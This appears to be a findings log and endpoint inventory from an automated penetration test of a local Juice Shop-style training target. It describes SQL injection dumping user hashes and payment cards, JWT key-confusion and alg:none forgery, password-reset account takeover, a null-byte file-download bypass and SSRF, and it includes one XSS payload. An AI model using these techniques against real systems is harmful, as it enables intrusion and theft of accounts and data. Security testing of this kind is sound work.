- **#224** (inferred) Sharpening the closed product-description path for the planner: the in-app Angular sink only needs markup that survives sanitize-html 1.4.2, and the sanitizer's text-handling quirks (unescaped `<` in text, verbatim entities inside kept href values, separator-less concatenation of dropped tags) plus the `lastLoginIp` sink that is never server-side sanitized make the JWT/lastLoginIp route and the still-unsolved restfulXss/persistedXss challenges the remaining candidates, not /api/Products.
- **#223** (observed) Stored XSS via the unauthenticated PUT /api/Products/:id -> product description is NOT achievable on http://juice:3000: the write succeeds (200) and persists, but the server sanitizes the description with sanitize-html 1.4.2 (strict allowlist, all event handlers/javascript: URLs/iframe/img/svg stripped) before it is stored, so GET /api/Products/1, /rest/products/search and /rest/basket only ever return HTML-safe markup even though the Angular client does render it through bypassSecurityTrustHtml ([innerHTML]) with no CSP.
- **#222** (observed) The lastLoginIp DOM-XSS chain on http://juice:3000 works through DB mass assignment, not through the HTTP header: the Angular component pipes the JWT claim data.lastLoginIp through bypassSecurityTrustHtml(`<small>${lastLoginIp}</small>`) into an [innerHTML] binding on #/privacy-security/last-login-ip, and while GET /rest/saveLoginIp sanitizes True-Client-IP with sanitize-html 1.4.2, unauthenticated POST /api/Users mass assignment and alg:none-authenticated PUT /api/Users/:id store the payload raw so the next login embeds it verbatim in the token.
- **#220** (observed) Business-logic abuse on http://juice:3000 is confirmed in two places: an empty POST /rest/deluxe-membership body upgrades any customer to the paid deluxe role for free (role/deluxeToken written, freeDeluxeChallenge solved), and the soft-deleted product 10 (Christmas Super-Surprise-Box 2014) can be added to a basket and checked out despite deletedAt being set (christmasSpecialChallenge solved, order fe01-ae704f2bbb6434cc); the publicly served /encryptionkeys/premium.key leaks the premium paywall key material, the basket API accepts negative quantities (quantity -100 persisted) although the "Payback Time" negative-total checkout was not reached, and coupon redemption via PUT /rest/basket/:id/coupon rejects all codes tried (404 Invalid coupon) with the client-side campaign code table and XOR-obfuscated 2013 coupons recovered for forging leads.
- **#217** (observed) The unauthenticated product search API GET http://juice:3000/rest/products/search?q= is SQL-injectable (error-, UNION- and boolean-based all confirmed) and was used to dump the whole SQLite schema plus all 28 users' unsalted MD5 password hashes, payment cards and security answers — a second, data-extraction injection point independent of the login SQLi.
- **#216** (observed) The untested JWT-gated B2B API on http://juice:3000/b2b/v2 exposes only POST /orders (spec leaked unauthenticated via /api-docs/swagger-ui-init.js); it authenticates correctly (401 without token) but accepts forged key-confusion tokens (HS256 and HS384 with jwt.pub as HMAC secret, even for non-existent user id 999) and then ignores/echoes all order data with zero validation, so no cross-tenant order manipulation, mass assignment, price tampering or business-logic abuse is reachable — B2B orders are never persisted and there is no list/delete/product endpoint.
- **#214** (observed) http://juice:3000/rest/user/reset-password combined with unauthenticated POST http://juice:3000/api/SecurityAnswers and the unauthenticated security-question disclosure gives token-less, form-encoded (cross-site forgeable), unthrottled takeover of any account, while /rest/user/change-password is a CSRF-tokenless state-changing GET that (not being cookie-authenticated) is not cross-site CSRF-able but does skip the current-password check when current is omitted and accepts unsigned alg=none / jwt.pub-signed HS256 tokens for any data.id, enabling password-set takeover of arbitrary accounts.
- **#213** (observed) The POST /profile/image/url feature of http://juice:3000 makes server-side fetches on behalf of the authenticated user (blind SSRF), but no channel was found to disclose fetched response bodies, so internal-service access could not be escalated in this run.
- **#205** (observed) http://juice:3000 has broken access control on writes (unauthenticated PUT /api/Products/:id permanently modifies catalogue data, unauthenticated PUT /rest/products/:id/reviews creates spoofable reviews) and exposes its /ftp static directory, whose ".md/.pdf only" filter is bypassed with a double-encoded null byte (%2500.md) to download confidential and backup files including a KeePass database.
- **#202** (observed) Client-side injection assessment of http://juice:3000: a real DOM XSS sink exists in the search page (q -> bypassSecurityTrustHtml -> [innerHTML], PoC http://juice:3000/#/search?q=<img src=x onerror=alert(1)>, no CSP, not runtime-verified because no browser is available), while the review, track-order, feedback and HTTP-header XSS candidates were ruled out (review text is rendered with escaping/interpolation even though unauthenticated PUT stores raw HTML; track-order strips the orderId to alphanumerics; feedback comments are sanitized to empty; JWT lastLoginIp stays empty) and Socket.IO accepts anonymous clients that then receive other users' challenge-solved flags.
- **#198** (observed) Authentication on http://juice:3000 is fully bypassable: SQL injection in POST /rest/user/login issues an admin JWT, and the publicly served /encryptionkeys/jwt.pub allows RS256→HS256 key-confusion forgery of arbitrary-identity tokens that the server accepts.

## Assets

### subdomain (1)
- `juice`

### service (4)
- `http://juice:3000|` · parent: juice
- `|`
- `http://juice:3000/socket.io/?eio=4&transport=polling|` · parent: juice
- `http://juice:3000/ftp/|` · parent: juice

### endpoint (35)
- `http://juice:3000/rest/products/search?q=|get` · parent: http://juice:3000|
- `http://juice:3000/api-docs/swagger-ui-init.js|get` · parent: http://juice:3000|
- `http://juice:3000/b2b/v2/orders|post` · parent: http://juice:3000|
- `http://juice:3000/rest/user/change-password|get` · parent: http://juice:3000|
- `http://juice:3000/api/securityanswers|post` · parent: http://juice:3000|
- `http://juice:3000/rest/user/reset-password|post` · parent: http://juice:3000|
- `http://juice:3000/profile/image/file|post` · parent: http://juice:3000|
- `http://juice:3000/profile/image/url|post` · parent: http://juice:3000|
- `http://juice:3000/ftp/|` · parent: http://juice:3000|
- `http://juice:3000/rest/products/{id}/reviews|put` · parent: http://juice:3000|
- `http://juice:3000/api/products/{id}|put` · parent: http://juice:3000|
- `http://juice:3000/main.js|get` · parent: http://juice:3000|
- `http://juice:3000/rest/saveloginip|get` · parent: http://juice:3000|
- `http://juice:3000/socket.io/|get/post (eio=4 polling)` · parent: http://juice:3000|
- `http://juice:3000/rest/captcha|get` · parent: http://juice:3000|
- `http://juice:3000/api/feedbacks|get/post` · parent: http://juice:3000|
- `http://juice:3000/api/securityquestions|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/authentication-details|get` · parent: http://juice:3000|
- `|get` · parent: |
- `http://juice:3000/rest/products/:id/reviews|put` · parent: http://juice:3000|
- `http://juice:3000/api/products/:id|put` · parent: http://juice:3000|
- `http://juice:3000/rest/memories|get` · parent: http://juice:3000|
- `http://juice:3000/rest/track-order/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/1/reviews|put/get/patch` · parent: http://juice:3000|
- `http://juice:3000/#/search?q=|get` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/jwt.pub|get` · parent: http://juice:3000|
- `http://juice:3000/file-upload|post` · parent: http://juice:3000|
- `http://juice:3000/metrics|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/change-password?current=&new=&repeat=|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/security-question?email=<email>|get` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/premium.key|get` · parent: http://juice:3000|
- `http://juice:3000/ftp/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/{id}/reviews|` · parent: http://juice:3000|
- `http://juice:3000/#/track-result?id=<orderid>|` · parent: http://juice:3000|
- `http://juice:3000/b2b/v2|` · parent: http://juice:3000|

